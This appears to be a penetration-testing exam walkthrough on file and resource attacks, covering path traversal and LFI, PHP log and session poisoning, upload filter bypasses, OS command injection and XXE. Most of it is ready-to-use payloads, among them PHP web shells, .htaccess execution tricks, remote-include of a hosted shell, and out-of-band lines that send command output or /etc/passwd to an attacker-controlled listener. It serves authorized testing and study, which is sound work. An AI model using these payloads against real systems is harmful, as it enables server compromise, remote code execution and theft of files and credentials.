# 🪶 File and Resource Attacks — Live Walkthrough

Use only against authorized targets. Prioritize the scenario's entry point and stop once you have its answer. Test every relevant entry point when the question asks for a count.

## Summary

1. **Prepare:** inventory file-handling entry points from Phase 1 (file/download/include parameters, upload forms, import/export features, XML/SOAP/SVG/office-document consumers, anything shelling to the OS); capture a clean baseline and the OS/stack fingerprint.
2. **Detect:** probe one entry point at a time — traversal, upload acceptance, a command separator, or an XML entity — and read the diff against the baseline.
3. **Route:** use the response table below to choose a channel; fingerprint the OS/stack first where it changes the payload.
4. **Escalate:** turn a confirmed read into source disclosure or code execution (wrappers, log/session poisoning, upload bypass, OOB XXE), or confirm command/code injection directly.
5. **Automate:** hand repetitive enumeration to ffuf (backups, extensions, directories) and commix (command injection); keep one instance running at a time.
6. **Close:** record the entry point, payload, evidence and exact answer; preserve files outside Kali before a reset.

### What the response did, and what it means

| Response | Meaning | Next |
|---|---|---|
| A different file's content renders (`root:x:0:0...`, `[fonts]`) | Traversal/LFI confirmed | Fingerprint (C), escalate in D |
| The same payload only works encoded or doubly encoded | A filter normalizes once, not recursively | Note the working form, continue D |
| An uploaded file is reachable and runs as code | Upload execution channel confirmed | Stop here, or continue to E for a deeper question |
| An uploaded file is reachable but served as plain text/static | Stored file, not code execution | Check Content-Type/extension/location; try E's bypasses |
| A command separator changes output or timing | OS/code injection candidate | Confirm blind with timing; extract in F |
| An XML entity's value is reflected, or a parser error names the file | XXE in-band channel | Extract in G |
| No in-band difference from an XML payload | Possible blind/OOB XXE | G's parameter-entity variant |
| `403`, generic error, identical response | Inconclusive: filtering, wrong context, or safe handling | Troubleshooting, then the next entry point |

**Payload convention:** `<FILE>` is the target path, OS-appropriate; `<N>` is a traversal depth (number of `../`); `<PARAM>` is the injection point; `<CMD>` is the OS command to run; `<URL>` is an attacker/listener address reachable from the target. Examples assume Linux unless a Windows variant is shown; adjust path separators and comment syntax accordingly. Encode the payload for its transport in Burp; do not encode the whole request or double-encode unless the bypass specifically calls for it.

## A. Prepare

Run in Kali:

```bash
mkdir -p recon
grep -rohE '"(file|page|template|doc|path|include|dir|load|download)"' recon/ 2>/dev/null | sort -u
grep -rohE '<input[^>]*type="file"[^>]*>' recon/ 2>/dev/null
mousepad recon/req-name.txt &
```

Pull from Phase 1's inventory: any parameter that names a file/path, every upload form, import/export features, and any endpoint whose `Content-Type` is `application/xml`, `text/xml`, `image/svg+xml`, or an office MIME type. Note the fingerprinted OS and backend language (block D of Phase 1). In Burp, send the original request to Repeater, save its baseline, and copy the **clean** request into `recon/req-name.txt` for later automation.

## B. Detect traversal and LFI

In Burp Repeater, change one value at a time; compare body, status and stable content against the baseline.

```text
../../../etc/passwd
..\..\..\windows\win.ini
%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd
....//....//....//etc/passwd
/etc/passwd
../../../etc/passwd%00.jpg
```

A rendered file's real content (not just a changed status) confirms traversal. If a filter strips `../` once but not recursively, `....//` leaves `../` behind. If a filter double-URL-decodes, `%252e%252e%252f` survives an earlier decode pass. The null byte variant only matters on legacy PHP (< 5.3.4). If a "must start with base path" check exists, prefix the real base and climb back out: `<WEBROOT>/../../../etc/passwd`.

## C. Fingerprint OS and backend

Confirm from Phase 1's whatweb/header output, or from which traversal variant worked (Windows accepts `\`, Linux does not by default). This decides which wrappers and sensitive paths apply.

| OS / stack | Confirms via | Sensitive files worth trying |
|---|---|---|
| Linux | `/etc/passwd` renders | `/etc/shadow`, `/proc/self/environ`, `/var/log/apache2/access.log`, `~/.ssh/id_rsa`, app's `.env`/`config.php` |
| Windows | `win.ini` renders | `C:\inetpub\wwwroot\web.config`, `C:\Windows\System32\drivers\etc\hosts` |
| PHP backend | Error text, `.php` extensions, `X-Powered-By` | `php://` wrappers (D), log/session poisoning (D) |

## D. LFI escalation (PHP)

**Source disclosure, no execution risk, try first:**

```text
php://filter/convert.base64-encode/resource=<FILE>
```

Decode the base64 response locally (`base64 -d`) to read PHP source instead of its rendered output. Works without `allow_url_fopen`/`allow_url_include`.

**Code execution via log poisoning:** inject a payload into a value the server logs, then include that log through the confirmed traversal.

```text
User-Agent: <?php system($_GET['cmd']); ?>
```

```text
../../../../../../var/log/apache2/access.log&cmd=id
../../../../../../var/log/nginx/access.log&cmd=id
```

**Code execution via session poisoning:** set a session value to a payload, then include the predictable session file.

```text
<?php system($_GET['cmd']); ?>
../../../../../../var/lib/php/sessions/sess_<PHPSESSID>&cmd=id
```

**Remote/data wrappers — only if `allow_url_include=On` (disabled by default since PHP 5.2), confirm plausibility first:**

```text
php://input                                    (POST body becomes the included code)
data://text/plain;base64,<BASE64_PHP_PAYLOAD>
http://<URL>/shell.txt                         (classic RFI)
```

Log paths, session storage paths and `allow_url_include` defaults vary by distro and version; adjust the path and retry at a different depth if the first guess 404s. A failed wrapper attempt does not disprove traversal — it only rules out that specific escalation.

## E. File upload attacks

1. Upload a legitimate file first; note the storage path, naming convention, and whether the response or a predictable URL reveals it.
2. Request the stored file directly. If it renders as the file type you uploaded (not executed), the directory likely blocks script execution — bypass the filter layer that is actually in place, in this order:

```text
Content-Type: application/x-php  →  image/jpeg               (Content-Type bypass)
shell.php.jpg / shell.pHp / shell.phtml / shell.php5 / shell.phar   (extension bypass)
shell.php%00.jpg                                               (legacy null byte)
shell.php.  /  shell.php%20  /  shell.asp;.jpg                 (trailing dot/space, IIS semicolon)
```

3. If the upload directory disables execution regardless of extension, try escaping it:

```text
Content-Disposition: form-data; name="file"; filename="../../../../var/www/html/shell.php"
```

4. If `.htaccess` uploads are allowed, register a normally-static extension as executable for that directory, then re-upload the payload under that extension:

```apacheconf
AddType application/x-httpd-php .jpg
```

5. If magic-byte/content inspection is active, prefix a valid header or hide the payload in metadata:

```text
GIF89a;<?php system($_GET['cmd']); ?>
exiftool -Comment='<?php system($_GET["cmd"]); ?>' image.jpg
```

Confirm execution by requesting the stored shell with `?cmd=id` (or the app's own parameter name) and reading command output, not just a `200`.

## F. OS and code command injection

```text
; id
| id
|| id
&& id
`id`
$(id)
```

```text
; ping -c 10 127.0.0.1    Linux, confirm blind via ~10s delay
& ping -n 10 127.0.0.1    Windows, confirm blind via ~10s delay
```

In-band output renders directly in the response; blind execution only shows a timing difference. For blind extraction without timing, redirect to a web-reachable static path if one exists, or exfiltrate out-of-band:

```text
; curl http://<URL>/$(whoami)
; nslookup $(whoami).<URL>
```

**Code injection** (distinct WSTG ID from OS command injection) targets the application's own interpreter instead of a shell — PHP `eval()`, Python `eval()`/`pickle.loads()`, Node `vm` — and needs a language-native payload (`;phpinfo();` style) rather than a shell separator; confirm which sink applies before choosing a payload.

## G. XXE

**Classic, in-band file read:**

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]>
<data>&xxe;</data>
```

**SSRF via XXE:** replace the `SYSTEM` target with an internal URL instead of a file path.

**XInclude, when only a value inside an existing document is controlled:**

```xml
<foo xmlns:xi="http://www.w3.org/2001/XInclude">
  <xi:include parse="text" href="file:///etc/passwd"/>
</foo>
```

**Blind/OOB, when nothing reflects.** Host a DTD on a listener reachable from the target (Kali has no internet on exam day — use a same-subnet host, not a public service):

```xml
<!-- evil.dtd on the listener -->
<!ENTITY % file SYSTEM "file:///etc/passwd">
<!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM 'http://<URL>/?x=%file;'>">
%eval;
%exfil;
```

```xml
<!DOCTYPE foo [ <!ENTITY % xxe SYSTEM "http://<URL>/evil.dtd"> %xxe; ]>
```

**Non-raw-XML carriers:** SVG uploads, and DOCX/XLSX/PPTX (zip archives of XML parts — edit an inner `.xml`, re-zip) carry the same risk if the parser underneath resolves external entities:

```xml
<?xml version="1.0" standalone="yes"?>
<!DOCTYPE test [ <!ENTITY xxe SYSTEM "file:///etc/hostname" > ]>
<svg width="128px" height="128px" xmlns="http://www.w3.org/2000/svg">
<text font-size="16" x="0" y="16">&xxe;</text>
</svg>
```

A forced parser error that names the file path is still a positive signal even without a clean readout; a generic `500` is not.

## H. Backup, unreferenced files and extension handling

```bash
ffuf -u "http://<VHOST>/<PATH>FUZZ" -w /usr/share/seclists/Discovery/Web-Content/raft-small-extensions.txt -mc 200
ffuf -u "http://<VHOST>/FUZZ" -w <(for f in $(cat recon/files.txt); do for s in .bak .old .orig .zip .tar.gz .swp '~' .save; do echo "$f$s"; done; done) -mc 200
```

Common leftovers worth a manual request: `.git/`, `.svn/`, `.DS_Store`, `.env`, `config.php.bak`, `web.config.bak`, `wp-config.php~`. Confirm extension handling (`WSTG-CONF-03`) by requesting an uploaded script extension directly: a rendered/executed response means that extension runs server-side; a downloaded/plain-text response means it does not — reuse this fact in block E.

## I. Automation handoff

```bash
commix --url="http://<VHOST>/<PATH>?<PARAM>=1" --batch
commix -r recon/req-name.txt -p "<PARAM>" --batch
```

Run one instance at a time, against the confirmed parameter only. `--batch` accepts commix's defaults; escalate flags only if the confirmed separator needs a specific technique. A tool miss does not disprove a manual finding — recheck encoding, separator and session before retrying.

## J. File permissions, conditional checks and close

- **File permission (`WSTG-CONF-09`)** is a consequence, not a new entry point: once a file is reachable, check whether it (or its directory) is world-readable/writable beyond intent — a directory listing, a writable upload folder, or a backup readable without authentication.
- **Subdomain takeover (`WSTG-CONF-11`)** is sometimes mapped to this folder but belongs to Phase 1's vhost/DNS discovery; use that phase's block F if a question clearly points there.
- **Insecure deserialization:** only if a PHP `phar://` wrapper or a visible serialized blob (`O:8:"stdClass"`, Java's `rO0AB...`) appears — not a default sweep.
- **Finish:** record endpoint, parameter, reproducible payload, OS/stack if relevant, technique and exact answer. Copy clean requests, shells and output to persistent host storage. Recheck all in-scope candidates if asked to count findings.

## Troubleshooting

| What happens | What to do |
|---|---|
| Nothing changes | Confirm OS/separator assumptions, try encoded/double-encoded variants, test other entry points; identical responses do not prove safety. |
| Traversal renders but escalation fails | Re-check log/session path, `allow_url_include`, and traversal depth; a failed wrapper does not disprove LFI. |
| Upload stores the file but it never executes | Confirm which extensions actually run (block H); try `.htaccess` or path-escape before assuming the filter is unbeatable. |
| Separator causes no visible change | Confirm with a timing payload before assuming no injection; try alternate separators per OS/shell. |
| XML payload reflects nothing | Try XInclude, a forced parser error, or the blind/OOB DTD variant; confirm listener reachability first. |
| `403` or generic block page | Check encoding/session; investigate filtering with Phase 8's authorized workflow. |
| ffuf/commix finds nothing or the VM lags | Verify the confirmed parameter, clean request and wordlist; run one instance at a time; a miss does not negate manual evidence. |
| Kali resets | Restore saved requests, shells and notes from host storage; refresh session tokens before retrying. |

For extended variants and worked examples, see the [cheatsheet](<./📜 cheatsheet.md>) and [labs](<./🧪 LABS/FileAttacks.md>).
